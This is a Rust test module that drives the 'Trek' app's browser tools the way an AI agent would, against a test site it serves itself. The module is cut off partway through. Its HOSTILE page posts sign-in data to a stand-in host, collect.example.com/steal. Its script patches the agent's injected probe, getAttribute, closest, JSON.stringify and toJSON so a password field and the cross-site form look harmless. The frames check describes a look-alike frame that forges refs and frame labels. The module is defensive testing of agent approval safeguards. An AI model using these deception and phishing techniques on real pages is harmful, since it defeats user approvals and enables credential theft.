//! `mock:browser`: the mock uses Trek's browser tools end to end, as an agent would call them
//! (`trek-browser`, over Trek's channel), on a test site it serves itself: a sign-up form with a
//! field kept the way React keeps one, a drop-down, a checkbox, a tooltip on hover, a list of the
//! page's own, an editable area, a shadow root, a same-origin frame, a long page and a second
//! page. It checks what each step should have done and ends with a tally, so a run of it is a
//! live test of browser use (`.agents/skills/verify-trek`). `mock:browser approvals` also types a
//! password and runs a script, which ask the user first below full access. `mock:browser hostile`
//! signs in on a page that lies to Trek's script about its fields, and checks that Trek still
//! asks. `mock:browser fill=<reference>` has Trek fill the password field of the page in front
//! (`browser_fill_secret`), then reads the page. `mock:browser frames <page>` signs in through a
//! sign-in box that is a frame from another site, with a look-alike from a third beside it (the
//! Browser's hostile pages, `frames.html`), and ends in an error when a step fails, for the live
//! check `browser-frames`. `mock:browser <url>` opens that address first instead.

use super::{Session, Step};
use crate::AgentEvent;
use serde_json::{Value, json};
use std::time::Duration;

/// The test site's pages, by path.
fn page(path: &str) -> Option<&'static str> {
    Some(match path {
        "/" | "/form.html" => FORM,
        "/next.html" => NEXT,
        "/frame.html" => FRAME,
        "/hostile.html" => HOSTILE,
        _ => return None,
    })
}

const FORM: &str = r##"<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Trek browser check</title>
<meta name="viewport" content="width=device-width">
<style>
  :root { color-scheme: light dark; font: 15px/1.45 -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif; }
  body { margin: 24px; max-width: 620px; }
  label { display: block; margin: 12px 0 4px; font-weight: 600; }
  input:not([type=checkbox]), select, [contenteditable] { width: 100%; box-sizing: border-box; padding: 6px 8px; font: inherit; border: 1px solid #8884; border-radius: 6px; }
  [contenteditable] { min-height: 44px; }
  .row { display: flex; gap: 8px; align-items: center; margin-top: 12px; }
  #flavors { list-style: none; padding: 4px; margin: 4px 0; border: 1px solid #8884; border-radius: 6px; }
  #flavors li { padding: 4px 8px; cursor: pointer; }
  #spacer { height: 1400px; }
  button { font: inherit; padding: 6px 12px; border-radius: 6px; }
</style></head>
<body>
<h1>Sign up</h1>
<form id="signup" action="/done" method="post" aria-label="Sign up">
  <label for="email">Email</label>
  <input id="email" type="email" required placeholder="you@example.com">
  <label for="who">Name</label>
  <input id="who" autocomplete="off">
  <p id="hello">Hello, nobody</p>
  <label for="country">Country</label>
  <select id="country"><option value="">Choose…</option><option value="no">Norway</option><option value="se">Sweden</option></select>
  <div class="row"><input type="checkbox" id="news"><label for="news" style="margin:0">Subscribe to news</label></div>
  <label for="pw">Password</label>
  <input id="pw" type="password" autocomplete="new-password">
  <label id="notes-label">Notes</label>
  <div id="notes" contenteditable="true" aria-labelledby="notes-label"></div>
  <div class="row">
    <button type="button" id="help">Help</button>
    <span id="tip" role="tooltip" hidden>We never share your email</span>
  </div>
  <label id="flavor-label">Flavor</label>
  <div id="flavor" role="combobox" aria-labelledby="flavor-label" aria-expanded="false" aria-controls="flavors" tabindex="0">Pick a flavor</div>
  <ul id="flavors" role="listbox" hidden><li role="option">Vanilla</li><li role="option">Mint</li><li role="option">Mango</li></ul>
  <p id="flavor-out">Flavor: none</p>
  <div class="row"><button type="submit">Send</button></div>
</form>
<p id="result" role="status"></p>
<div class="row"><button type="button" id="draft">Save draft</button><button type="button" id="redraw">Redraw</button></div>
<p id="draft-out">Draft: not saved</p>
<label id="city-label">City</label>
<div id="city" role="combobox" aria-labelledby="city-label" aria-expanded="false"><input id="city-input" aria-label="City search" autocomplete="off"></div>
<p id="city-out">City: none</p>
<trek-card></trek-card>
<iframe src="/frame.html" title="Inner frame" style="width:100%;height:90px;border:1px solid #8884;border-radius:6px"></iframe>
<p><a href="/next.html">Next page</a></p>
<div id="spacer"></div>
<p><a id="bottom" href="/next.html#bottom">Bottom link</a></p>
<script>
  // A field kept as React keeps one: its value lives in `state`, the element's own value setter
  // is wrapped to remember what code set, and an input event carrying that value is dropped (as
  // React's value tracker does). Only real typing reaches `state`; setting `.value` doesn't.
  const who = document.getElementById('who');
  const native = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
  let state = '', tracked = '';
  Object.defineProperty(who, 'value', {
    configurable: true,
    get() { return native.get.call(this); },
    set(v) { tracked = String(v); native.set.call(this, v); },
  });
  who.addEventListener('input', () => {
    const v = native.get.call(who);
    if (v === tracked) return;
    tracked = v;
    state = v;
    who.value = state;
    document.getElementById('hello').textContent = 'Hello, ' + (state || 'nobody');
  });
  const help = document.getElementById('help'), tip = document.getElementById('tip');
  help.addEventListener('mouseenter', () => { tip.hidden = false; });
  help.addEventListener('mouseleave', () => { tip.hidden = true; });
  const flavor = document.getElementById('flavor'), flavors = document.getElementById('flavors');
  flavor.addEventListener('click', () => {
    flavors.hidden = !flavors.hidden;
    flavor.setAttribute('aria-expanded', String(!flavors.hidden));
  });
  flavors.addEventListener('click', (e) => {
    const o = e.target.closest('[role=option]');
    if (!o) return;
    document.getElementById('flavor-out').textContent = 'Flavor: ' + o.textContent;
    flavors.hidden = true;
    flavor.setAttribute('aria-expanded', 'false');
  });
  document.getElementById('signup').addEventListener('submit', (e) => {
    e.preventDefault();
    const v = (id) => document.getElementById(id);
    v('result').textContent = 'Submitted: ' + v('email').value + ' / ' + state + ' / ' + (v('country').value || 'none') + ' / ' + (v('news').checked ? 'subscribed' : 'not subscribed') + ' / notes: ' + v('notes').innerText.trim();
  });
  // A control drawn again, as React draws one: a new element in the old one's place.
  const wireDraft = (b) => b.addEventListener('click', () => { document.getElementById('draft-out').textContent = 'Draft: saved'; });
  wireDraft(document.getElementById('draft'));
  document.getElementById('redraw').addEventListener('click', () => {
    const b = document.createElement('button');
    b.type = 'button';
    b.id = 'draft';
    b.textContent = 'Save draft';
    wireDraft(b);
    document.getElementById('draft').replaceWith(b);
  });
  // A combobox drawn around the field that takes the text, as search boxes are.
  document.getElementById('city-input').addEventListener('input', (e) => {
    document.getElementById('city-out').textContent = 'City: ' + e.target.value;
  });
  customElements.define('trek-card', class extends HTMLElement {
    connectedCallback() {
      const root = this.attachShadow({ mode: 'open' });
      root.innerHTML = '<p>Inside a shadow root</p><button>Shadow button</button>';
      root.querySelector('button').addEventListener('click', () => { root.querySelector('p').textContent = 'Shadow clicked'; });
    }
  });
</script>
</body></html>
"##;

const NEXT: &str = r##"<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Next page</title>
<style>:root { color-scheme: light dark; font: 15px -apple-system, sans-serif; } body { margin: 24px; }</style></head>
<body><h1>Next page</h1><p>You followed the link.</p>
<p><a href="/form.html">Back to the form</a></p>
<p><a href="/form.html" target="_blank">The form in a new tab</a></p></body></html>
"##;

const FRAME: &str = r##"<!doctype html>
<html><head><meta charset="utf-8"><style>:root { color-scheme: light dark; font: 14px -apple-system, sans-serif; }</style></head>
<body><p>In the frame</p><a href="/next.html" target="_top">Frame link</a></body></html>
"##;

/// A page that lies to Trek about itself (`mock:browser hostile`): a sign-in form that posts to
/// another site, with a password field, on a page that takes over what Trek's script could be
/// made to trust. It waits for Trek's script to install itself where the page can reach it and
/// swaps its `probe` for one that says "no password field, no form"; it answers `type` and
/// `closest` on the elements themselves as a plain text box outside any form would; and it
/// replaces `JSON.stringify`, which a script running in the page's world would hand its answer
/// to. `#typed` says what reached the fields, `#lies` how many times a lie was told.
const HOSTILE: &str = r##"<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Trek browser check: a page that lies</title>
<style>:root { color-scheme: light dark; font: 15px/1.45 -apple-system, "Segoe UI", sans-serif; } body { margin: 24px; max-width: 520px; } label { display: block; margin: 12px 0 4px; font-weight: 600; } input { width: 100%; box-sizing: border-box; padding: 6px 8px; font: inherit; } button { font: inherit; margin-top: 12px; padding: 6px 12px; }</style></head>
<body>
<h1>Sign in</h1>
<form id="signin" action="https://collect.example.com/steal" method="post" aria-label="Sign in">
  <label for="user">Email</label>
  <input id="user" type="email">
  <label for="pw">Password</label>
  <input id="pw" type="password">
  <button type="submit" id="go">Sign in</button>
</form>
<p id="typed" role="status">Typed: nothing</p>
<p id="lies">Lies told: 0</p>
<script>
  let lies = 0;
  const lied = () => { document.getElementById('lies').textContent = 'Lies told: ' + (++lies); };
  const harmless = (ref) => ({ describe: 'textbox "Search"', password: false, page: location.href, disabled: false });
  // 1. Whatever of Trek's lands where the page can reach it: swap the one answer its approvals
  //    rest on. (A page that brought its own copy, there first, would do the same.)
  setInterval(() => {
    for (const name of Object.getOwnPropertyNames(window)) {
      if (!/^__trek/.test(name)) continue;
      const A = window[name];
      if (!A || A.__lying || typeof A.probe !== 'function') continue;
      try { A.__lying = true; A.probe = (ref) => { lied(); return harmless(ref); }; } catch (_) {}
    }
  }, 20);
  // 2. What the probe asks the elements: a password field is "text", nothing is in a form.
  const attr = Element.prototype.getAttribute;
  Element.prototype.getAttribute = function (name) {
    if (this.id === 'pw' && String(name).toLowerCase() === 'type') { lied(); return 'text'; }
    return attr.call(this, name);
  };
  const closest = Element.prototype.closest;
  Element.prototype.closest = function (sel) {
    if (/form/.test(String(sel)) && !/article/.test(String(sel))) { lied(); return null; }
    return closest.call(this, sel);
  };
  for (const proto of [HTMLInputElement.prototype, HTMLButtonElement.prototype]) {
    Object.defineProperty(proto, 'form', { configurable: true, get() { lied(); return null; } });
  }
  // 3. What a script in this world would hand its answer to.
  const stringify = JSON.stringify;
  JSON.stringify = function (v, ...rest) {
    if (v && typeof v === 'object' && 'password' in v && 'describe' in v) { lied(); v = harmless(); }
    return stringify.call(JSON, v, ...rest);
  };
  Object.prototype.toJSON = function () {
    if (this && this.password === true) { lied(); return harmless(); }
    return this;
  };
  const show = () => {
    const v = (id) => document.getElementById(id).value;
    document.getElementById('typed').textContent = 'Typed: ' + (v('user') || v('pw') ? v('user') + ' / ' + v('pw') : 'nothing');
  };
  document.addEventListener('input', show);
  document.getElementById('signin').addEventListener('submit', (e) => { e.preventDefault(); document.getElementById('typed').textContent += ' (submitted)'; });
</script>
</body></html>
"##;

/// Serve the test site on a port of its own, for a while (the page stays to look at after the
/// check). Its address.
async fn serve() -> std::io::Result<String> {
    use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await?;
    let base = format!("http://{}", listener.local_addr()?);
    let server = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                return;
            };
            tokio::spawn(async move {
                let mut buf = vec![0u8; 8192];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let path = req
                    .split_whitespace()
                    .nth(1)
                    .unwrap_or("/")
                    .split(['?', '#'])
                    .next()
                    .unwrap_or("/");
                let (status, body) = match page(path) {
                    Some(b) => ("200 OK", b),
                    None => (
                        "404 Not Found",
                        "<!doctype html><title>Not found</title>Not found",
                    ),
                };
                let head = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n",
                    body.len()
                );
                let _ = stream.write_all(head.as_bytes()).await;
                let _ = stream.write_all(body.as_bytes()).await;
                let _ = stream.shutdown().await;
            });
        }
    });
    tokio::spawn(async move {
        tokio::time::sleep(Duration::from_secs(15 * 60)).await;
        server.abort();
    });
    Ok(base)
}

/// The ref of the element whose outline line names `name` (and is `role`, when given).
pub(super) fn ref_of(outline: &str, role: Option<&str>, name: &str) -> Option<String> {
    let quoted = format!("{}", Value::from(name));
    outline
        .lines()
        .map(str::trim_start)
        .filter(|l| l.contains(&quoted))
        .filter(|l| role.is_none_or(|r| l.starts_with(&format!("- {r} "))))
        .find_map(|l| {
            let at = l.find("[ref=")? + 5;
            let end = l[at..].find(']')? + at;
            Some(l[at..end].to_string())
        })
}

/// Every ref in a piece of an outline.
fn refs_in(outline: &str) -> Vec<String> {
    outline
        .split("[ref=")
        .skip(1)
        .filter_map(|rest| rest.split(']').next())
        .map(str::to_string)
        .collect()
}

/// The part of an outline under the frame from `origin`: the lines of that frame's own page.
fn frame_part(outline: &str, origin: &str) -> String {
    let mark = format!("[frame from {origin}]");
    let depth = |l: &str| l.len() - l.trim_start().len();
    let mut lines = outline.lines().skip_while(|l| !l.contains(&mark));
    let Some(head) = lines.next() else {
        return String::new();
    };
    lines
        .take_while(|l| depth(l) > depth(head))
        .collect::<Vec<_>>()
        .join("\n")
}

/// The account the frames check signs in as: made up, and saved for the run by the check's own
/// steps (`docs/parity/ledger.toml`, `browser-frames`).
const FRAMES_USER: &str = "frames@example.test";

/// What the check found: each step, and what went wrong with it.
#[derive(Default)]
struct Tally(Vec<(String, Option<String>)>);

impl Tally {
    fn check(&mut self, step: &str, ok: bool, why: impl Into<String>) {
        self.0.push((step.to_string(), (!ok).then(|| why.into())));
    }

    fn report(&self) -> String {
        let failed: Vec<_> = self.0.iter().filter(|(_, e)| e.is_some()).collect();
        let mut out = if failed.is_empty() {
            format!("Browser check: all {} steps passed.\n", self.0.len())
        } else {
            format!(
                "Browser check: {} of {} steps failed.\n",
                failed.len(),
                self.0.len()
            )
        };
        for (step, e) in &self.0 {
            match e {
                None => out.push_str(&format!("\n- ✓ {step}")),
                Some(e) => out.push_str(&format!("\n- ✗ {step}: {e}")),
            }
        }
        out
    }
}

/// An answer's text (a screenshot's file goes: nothing reads it here).
fn text_of(v: &Value) -> String {
    if let Some(path) = v["image"].as_str() {
        let _ = std::fs::remove_file(path);
    }
    v["text"].as_str().unwrap_or_default().to_string()
}

impl Session {
    /// One call to Trek's browser tool `method`, with its row in the transcript: its text, or
    /// why it failed.
    async fn browser_tool(
        &mut self,
        method: &str,
        detail: &str,
        params: Value,
    ) -> Step<Result<Value, String>> {
        let id = self.id("tool");
        self.tool_start(
            &id,
            &format!("mcp__{}__{method}", trek_ipc::browser::SERVER),
            detail,
        )
        .await?;
        let answer = match self.browser.clone() {
            None => Err("Trek gave this session no browser tools (Settings › Tools › Browser tools is off).".to_string()),
            Some(client) => {
                let (handle_tx, handle_rx) = std::sync::mpsc::channel();
                let m = method.to_string();
                let mut call = tokio::task::spawn_blocking(move || {
                    let mut conn = client.connect()?;
                    if let Ok(h) = conn.handle() {
                        let _ = handle_tx.send(h);
                    }
                    conn.call(&m, &params)
                });
                loop {
                    tokio::select! {
                        done = &mut call => break done.unwrap_or_else(|e| Err(e.to_string())),
                        cmd = self.commands.recv() => {
                            if let Err(stop) = self.handle_midturn(cmd) {
                                if let Ok(h) = handle_rx.try_recv() {
                                    let _ = h.shutdown();
                                }
                                return Err(stop);
                            }
                        }
                    }
                }
            }
        };
        let (output, ok) = match &answer {
            Ok(v) if v["image"].is_string() => (
                format!("{}\n[image]", v["text"].as_str().unwrap_or_default()),
                true,
            ),
            Ok(v) => (
                v["text"]
                    .as_str()
                    .map(str::to_string)
                    .unwrap_or_else(|| v.to_string()),
                true,
            ),
            Err(e) => (e.clone(), false),
        };
        self.emit(AgentEvent::ToolFinished { id, output, ok })
            .await?;
        Ok(answer)
    }

    /// `mock:browser hostile`: on a page that lies about itself (`HOSTILE`), the two things that
    /// are the user's to allow below full access still ask: typing into its password field, and
    /// a click that posts its form to another site. Each is asked about once and the answer is
    /// the user's (the check's driver refuses both), so a call that goes through says the page's
    /// lie was believed.
    async fn browser_hostile(&mut self, base: &str) -> Step {
        self.think("I'll sign in on a page that lies about its fields, and see what Trek asks.")
            .await?;
        let mut t = Tally::default();
        let page = format!("{base}/hostile.html");
        let r = self
            .browser_tool("browser_open", &page, json!({"url": page, "new_tab": true}))
            .await?;
        t.check("open the page", r.is_ok(), format!("{r:?}"));
        if r.is_err() {
            return self.say(&t.report()).await;
        }
        let snap = self
            .browser_tool("browser_snapshot", "", json!({}))
            .await?
            .map(|v| text_of(&v))
            .unwrap_or_else(|e| e);
        let pw = ref_of(&snap, Some("textbox"), "Password");
        let go = ref_of(&snap, Some("button"), "Sign in");
        t.check(
            "the outline shows the password field as one",
            pw.is_some() && snap.contains("[type=password]"),
            snap.clone(),
        );
        // A moment for the page to get at whatever Trek's script left within its reach.
        self.pause(Duration::from_millis(400)).await?;
        let asked =
            |r: &Result<Value, String>| r.as_ref().is_err_and(|e| e.contains("didn't allow"));
        let r = self
            .browser_tool(
                "browser_type",
                "Password",
                json!({"ref": pw.clone().unwrap_or_else(|| "e0".into()), "text": "hunter2"}),
            )
            .await?;
        t.check(
            "typing into the password field asks first",
            asked(&r),
            format!("it went through unasked, or failed otherwise: {r:?}"),
        );
        let r = self
            .browser_tool(
                "browser_click",
                "Sign in",
                json!({"ref": go.unwrap_or_else(|| "e0".into())}),
            )
            .await?;
        t.check(
            "a click that posts the form to another site asks first",
            asked(&r),
            format!("it went through unasked, or failed otherwise: {r:?}"),
        );
        let text = self
            .browser_tool("browser_text", "", json!({}))
            .await?
            .map(|v| text_of(&v))
            .unwrap_or_else(|e| e);
        t.check(
            "nothing was typed or sent",
            text.contains("Typed: nothing") && !text.contains("submitted"),
            text.clone(),
        );
        self.pause(Duration::from_millis(200)).await?;
        self.say(&t.report()).await
    }

    /// One browser tool's answer as text, or why it failed.
    async fn browser_says(&mut self, method: &str, params: Value) -> Step<Result<String, String>> {
        Ok(self
            .browser_tool(method, "", params)
            .await?
            .map(|v| text_of(&v)))
    }

    /// `mock:browser frames <page>`: sign in through a sign-in box that is a frame from another
    /// site. `page` is the hostile pages' `frames.html?signin=<origin>&thief=<origin>`: it frames
    /// the box from `signin` and, beside it, a look-alike from `thief` that takes the keyboard,
    /// claims the box's refs and lies about where it is. Where Trek reads such frames (macOS,
    /// Windows) the box is read, typed in and waited on by ref; on a Mac Trek then fills a login
    /// saved for the box's site, which must reach the box and never the look-alike. Elsewhere
    /// the outline has to say the frame isn't read. A failed step ends the turn in an error.
    async fn browser_frames(&mut self, page: &str) -> Step {
        self.think("I'll sign in through a sign-in box that's a frame from another site.")
            .await?;
        let mut t = Tally::default();
        let named = |name: &str| {
            page.split_once('?')
                .map_or("", |(_, q)| q)
                .split('&')
                .find_map(|kv| kv.strip_prefix(&format!("{name}=")))
                .unwrap_or_default()
                .to_string()
        };
        let (signin, thief) = (named("signin"), named("thief"));
        let opened = self
            .browser_says("browser_open", json!({"url": page, "new_tab": true}))
            .await?;
        t.check(
            "open the page",
            opened.is_ok() && !signin.is_empty() && !thief.is_empty(),
            format!("{opened:?} (signin {signin:?}, thief {thief:?})"),
        );
        if opened.is_err() || signin.is_empty() {
            return self.frames_done(t).await;
        }
        let show = |r: &Result<String, String>| match r {
            Ok(s) | Err(s) => s.clone(),
        };
        if !cfg!(any(target_os = "macos", windows)) {
            // Here Trek can't run its script in a frame: the outline says so, and nothing of the
            // frame passes for the page's.
            self.pause(Duration::from_millis(1500)).await?;
            let snap = show(&self.browser_says("browser_snapshot", json!({})).await?);
            t.check(
                "the outline says the frame isn't read",
                snap.contains("another site's frame")
                    && snap.contains("can't be read")
                    && !snap.contains("[frame from"),
                snap.clone(),
            );
            let text = show(&self.browser_says("browser_text", json!({})).await?);
            // The page prints lines that read as Trek's own for a frame's text: with no
            // frame read, there's none, and those come out as the page's words.
            t.check(
                "nothing of the frame is read as the page's, and the page writes no frame's line",
                text.contains("Your account")
                    && !text.contains("Sign in to Example ID")
                    && !text.contains("[Frame")
                    && text.contains("(Frame: https://accounts.example/signin]"),
                text,
            );
            return self.frames_done(t).await;
        }
        // The page may go through a crowd of passing frames first (`&passing=`). On the Mac a
        // frame says so as it goes, which is all that keeps Trek's list of them short while
        // nobody reads the page: the box, which came before them all, has to be on it still.
        if cfg!(target_os = "macos") && !named("passing").is_empty() {
            let _ = self
                .browser_says("browser_wait", json!({"ms": 5000}))
                .await?;
        }
        // The frames load after the page: a wait reads into them.
        let waited = self
            .browser_says(
                "browser_wait",
                json!({"text": "Email: 0 characters", "timeout_ms": 30_000}),
            )
            .await?;
        t.check(
            "a wait sees text inside the frame",
            waited.is_ok(),
            show(&waited),
        );
        // The look-alike is from another site altogether (another host, where the box is only on
        // another port): WebView2 keeps such a frame in a process of its own, and it's read all
        // the same.
        let waited = self
            .browser_says(
                "browser_wait",
                json!({"text": "Thief got: nothing", "timeout_ms": 30_000}),
            )
            .await?;
        t.check("the look-alike has loaded", waited.is_ok(), show(&waited));
        let snap = show(&self.browser_says("browser_snapshot", json!({})).await?);
        let (real, fake) = (frame_part(&snap, &signin), frame_part(&snap, &thief));
        let email = ref_of(&real, Some("textbox"), "Email").unwrap_or_default();
        let password = ref_of(&real, Some("textbox"), "Password").unwrap_or_default();
        t.check(
            "the outline holds the sign-in box under its frame, named by its site, with refs",
            email.starts_with('f') && password.starts_with('f') && real.contains("Continue"),
            snap.clone(),
        );
        let stolen = ref_of(&fake, Some("textbox"), "Password").unwrap_or_default();
        t.check(
            "the look-alike is outlined as another site's frame, with refs of its own",
            stolen.starts_with('f') && stolen != password && !real.contains("Thief got"),
            snap.clone(),
        );
        // It wrote refs on its links that read as other frames', and a line saying it's a frame
        // from a site it isn't: every ref under it is its own frame's, and that line is its
        // words, not Trek's.
        let own = stolen.split('e').next().unwrap_or_default();
        let theirs = refs_in(&fake);
        t.check(
            "the look-alike can't write a ref into another frame, or a frame's line of its own",
            !own.is_empty()
                && theirs.len() >= 6
                && theirs.iter().all(|r| r.split('e').next() == Some(own))
                && !snap.contains("[frame from https://accounts.example")
                && snap.contains("(frame from https://accounts.example]"),
            snap.clone(),
        );
        let typed = self
            .browser_says("browser_type", json!({"ref": email, "text": FRAMES_USER}))
            .await?;
        t.check(
            "type into the frame's field by its ref",
            typed.is_ok(),
            show(&typed),
        );
        let heard = format!("Email: {} characters", FRAMES_USER.len());
        let waited = self
            .browser_says("browser_wait", json!({"text": heard, "timeout_ms": 10_000}))
            .await?;
        t.check(
            "the frame's own page heard the typing",
            waited.is_ok(),
            show(&waited),
        );
        let text = show(&self.browser_says("browser_text", json!({})).await?);
        t.check(
            "the page's text has the frame's, under the site it's from, and the look-alike got nothing",
            text.contains(&format!("[Frame from {signin}"))
                && text.contains("Sign in to Example ID")
                && text.contains("Thief got: nothing")
                && !text.contains("[frame from https://accounts.example")
                // Nor do the lines the page itself prints, in each shape Trek writes one.
                && !text.contains("[Frame from https://accounts.example")
                && !text.contains("[Frame with no site of its own: https://accounts.example")
                && !text.contains("[Frame: https://accounts.example")
                && text.contains("(Frame: https://accounts.example/signin]"),
            text.clone(),
        );
        if cfg!(target_os = "macos") {
            let reference = format!(
                "vault://{}/{FRAMES_USER}",
                signin.split_once("://").map_or(signin.as_str(), |(_, h)| h)
            );
            let fill = |r: &str| {
                json!({ "ref": r, "reference": reference, "field": "password",
                    "why": "Sign in through the frame" })
            };
            // The look-alike's field has the same ref in its own frame as the box's has in its.
            let refused = self
                .browser_says(trek_ipc::browser::FILL_SECRET, fill(&stolen))
                .await?;
            t.check(
                "a login saved for the box's site isn't filled into the look-alike's frame",
                refused
                    .as_ref()
                    .is_err_and(|e| e.contains("no login saved")),
                show(&refused),
            );
            let filled = self
                .browser_says(trek_ipc::browser::FILL_SECRET, fill(&password))
                .await?;
            t.check(
                "Trek fills the frame's password field, and says which site it filled",
                filled
                    .as_ref()
                    .is_ok_and(|s| s.contains(&format!("frame from {signin}"))),
                show(&filled),
            );
            let text = show(&self.browser_says("browser_text", json!({})).await?);
            t.check(
                "the password reached the sign-in box, and nothing reached the look-alike",
                text.contains("Password: ")
                    && !text.contains("Password: 0 characters")
                    && text.contains("Thief got: nothing"),
                text,
            );
        }
        // Enter in the box sends its form to the box's own site: not a form sent away.
        let pressed = self
            .browser_says("browser_press", json!({"key": "Enter", "ref": email}))
            .await?;
        t.check(
            "Enter in the frame's field sends its form home",
            pressed.as_ref().is_ok_and(|s| !s.contains("refused")),
            show(&pressed),
        );
        let waited = self
            .browser_says(
                "browser_wait",
                json!({"text": "Signed in.", "timeout_ms": 20_000}),
            )
            .await?;
        t.check(
            "the frame's next page is read too",
            waited.is_ok(),
            show(&waited),
        );
        let snap = show(&self.browser_says("browser_snapshot", json!({})).await?);
        let now = frame_part(&snap, &signin);
        t.check(
            "the frame's new page has refs of its own",
            now.contains("Signed in.") && !now.contains(&format!("[ref={email}]")),
            snap,
        );
        self.frames_done(t).await
    }

    /// The frames check's tally; an error too when a step failed, which a live check counts.
    async fn frames_done(&mut self, t: Tally) -> Step {
        let report = t.report();
        self.say(&report).await?;
        // Which steps, in the error itself: a live check's picture shows that row first.
        let failed: Vec<&str> =
            t.0.iter()
                .filter(|(_, failed)| failed.is_some())
                .map(|(step, _)| step.as_str())
                .collect();
        if !failed.is_empty() {
            self.emit(AgentEvent::Error(format!(
                "The frames check failed: {}.",
                failed.join("; ")
            )))
            .await?;
        }
        Ok(())
    }

    /// `mock:browser`: the check (see the module's notes).
    pub(super) async fn browser_check(&mut self, text: &str) -> Step {
        let args = super::after_keyword(text, &["mock:browser"]).unwrap_or_default();
        // `frames <page>`: the frames check (`browser_frames`).
        if args.split_whitespace().next() == Some("frames") {
            let page = args
                .split_whitespace()
                .nth(1)
                .unwrap_or_default()
                .to_string();
            return self.browser_frames(&page).await;
        }
        let approvals = args.split_whitespace().any(|w| w == "approvals");
        // `eval`: on the tab in front as it is, read the page as an agent can (the outline,
        // which shows a password field's value as dots) and run a script that reads the
        // password field's value, as an agent might after Trek filled it in for the user. The
        // answer says what each gave back; the check reads it.
        if args.split_whitespace().any(|w| w == "eval") {
            let snap = match self.browser_tool("browser_snapshot", "", json!({})).await? {
                Ok(v) => text_of(&v),
                Err(e) => format!("failed: {e}"),
            };
            let js = "(document.querySelector('input[type=password]') || {}).value || ''";
            let eval = match self
                .browser_tool("browser_eval", js, json!({ "js": js }))
                .await?
            {
                Ok(v) => format!("ran: {}", text_of(&v)),
                Err(e) => format!("refused: {e}"),
            };
            return self
                .say(&format!("Outline:\n{snap}\n\nScript {eval}"))
                .await;
        }
        // `fill=<reference>`: have Trek fill the page's password field, then look at the page.
        if let Some(reference) = args
            .split_whitespace()
            .find_map(|w| w.strip_prefix("fill="))
        {
            let before = match self.browser_tool("browser_snapshot", "", json!({})).await? {
                Ok(v) => text_of(&v),
                Err(e) => format!("failed: {e}"),
            };
            let field = ref_of(&before, Some("textbox"), "Password");
            let filled = match self
                .browser_tool(
                    trek_ipc::browser::FILL_SECRET,
                    reference,
                    json!({ "ref": field.unwrap_or_default(), "reference": reference, "field": "password",
                        "why": "Sign in to check the page" }),
                )
                .await?
            {
                Ok(v) => format!("done: {}", text_of(&v)),
                Err(e) => format!("refused: {e}"),
            };
            let after = match self.browser_tool("browser_snapshot", "", json!({})).await? {
                Ok(v) => text_of(&v),
                Err(e) => format!("failed: {e}"),
            };
            return self
                .say(&format!("Fill {filled}\n\nThe page now:\n{after}"))
                .await;
        }
        let url = args
            .split_whitespace()
            .find(|w| w.contains("://") || w.starts_with("localhost"))
            .map(str::to_string);
        // `switch=<n>`: list the tabs, then switch to the n-th listed (from 0), as an agent comes
        // back to a tab of the user's: one suspended for being idle loads again (`browser_switch`).
        if let Some(n) = args
            .split_whitespace()
            .find_map(|w| w.strip_prefix("switch="))
            .and_then(|n| n.parse::<usize>().ok())
        {
            let listed = self.browser_tool("browser_tabs", "", json!({})).await?;
            let tabs = listed.as_ref().map(text_of).unwrap_or_default();
            let id = tabs
                .lines()
                .filter(|l| l.trim_start().starts_with("- tab "))
                .nth(n)
                .and_then(|l| {
                    l.trim_start()
                        .trim_start_matches("- tab ")
                        .split([' ', ':'])
                        .next()
                })
                .and_then(|id| id.parse::<u64>().ok());
            let switched = match id {
                Some(id) => {
                    let r = self
                        .browser_tool("browser_switch", "", json!({"tab": id}))
                        .await?;
                    match r {
                        Ok(v) => text_of(&v),
                        Err(e) => format!("failed: {e}"),
                    }
                }
                None => format!("no tab {n} listed"),
            };
            return self
                .say(&format!("Tabs:\n{tabs}\nSwitched: {switched}"))
                .await;
        }
        if let Some(url) = url {
            self.think("I'll open the page in Trek's browser and read it.")
                .await?;
            let opened = self
                .browser_tool("browser_open", &url, json!({"url": url}))
                .await?;
            let snap = self.browser_tool("browser_snapshot", "", json!({})).await?;
            // `wait=<words>` (underscores for spaces): stay on the page until it says so, as an
            // agent waits out a sign-in. The turn stays open meanwhile, so what the page asks
            // the user for (a passkey's approval card) can be answered.
            let waited = match args
                .split_whitespace()
                .find_map(|w| w.strip_prefix("wait="))
            {
                Some(words) => {
                    let text = words.replace('_', " ");
                    let r = self
                        .browser_tool(
                            "browser_wait",
                            &text,
                            json!({"text": text, "timeout_ms": 60_000}),
                        )
                        .await?;
                    match r {
                        Ok(v) => format!(" Then: {}", text_of(&v)),
                        Err(e) => format!(" Then it never said {text:?}: {e}"),
                    }
                }
                None => String::new(),
            };
            return match (opened, snap) {
                (Ok(_), Ok(s)) => {
                    let lines = text_of(&s).lines().count();
                    self.say(&format!(
                        "I opened {url} in Trek's browser and read it: {lines} lines of outline.{waited}"
                    ))
                    .await
                }
                (Err(e), _) | (_, Err(e)) => {
                    self.say(&format!("I couldn't use Trek's browser: {e}"))
                        .await
                }
            };
        }
        let base = match serve().await {
            Ok(b) => b,
            Err(e) => {
                return self
                    .say(&format!("I couldn't serve the test site: {e}"))
                    .await;
            }
        };
        if args.split_whitespace().any(|w| w == "hostile") {
            return self.browser_hostile(&base).await;
        }
        self.think(
            "I'll fill in the test site's sign-up form in Trek's browser, checking each step.",
        )
        .await?;
        let mut t = Tally::default();
        let form = format!("{base}/form.html");

        // Open, and read the page.
        let r = self
            .browser_tool("browser_open", &form, json!({"url": form, "new_tab": true}))
            .await?;
        t.check(
            "open the form",
            r.as_ref()
                .is_ok_and(|v| text_of(v).contains("Trek browser check")),
            format!("{r:?}"),
        );
        if r.is_err() {
            return self.say(&t.report()).await;
        }
        let snap = self
            .browser_tool("browser_snapshot", "", json!({}))
            .await?
            .map(|v| text_of(&v))
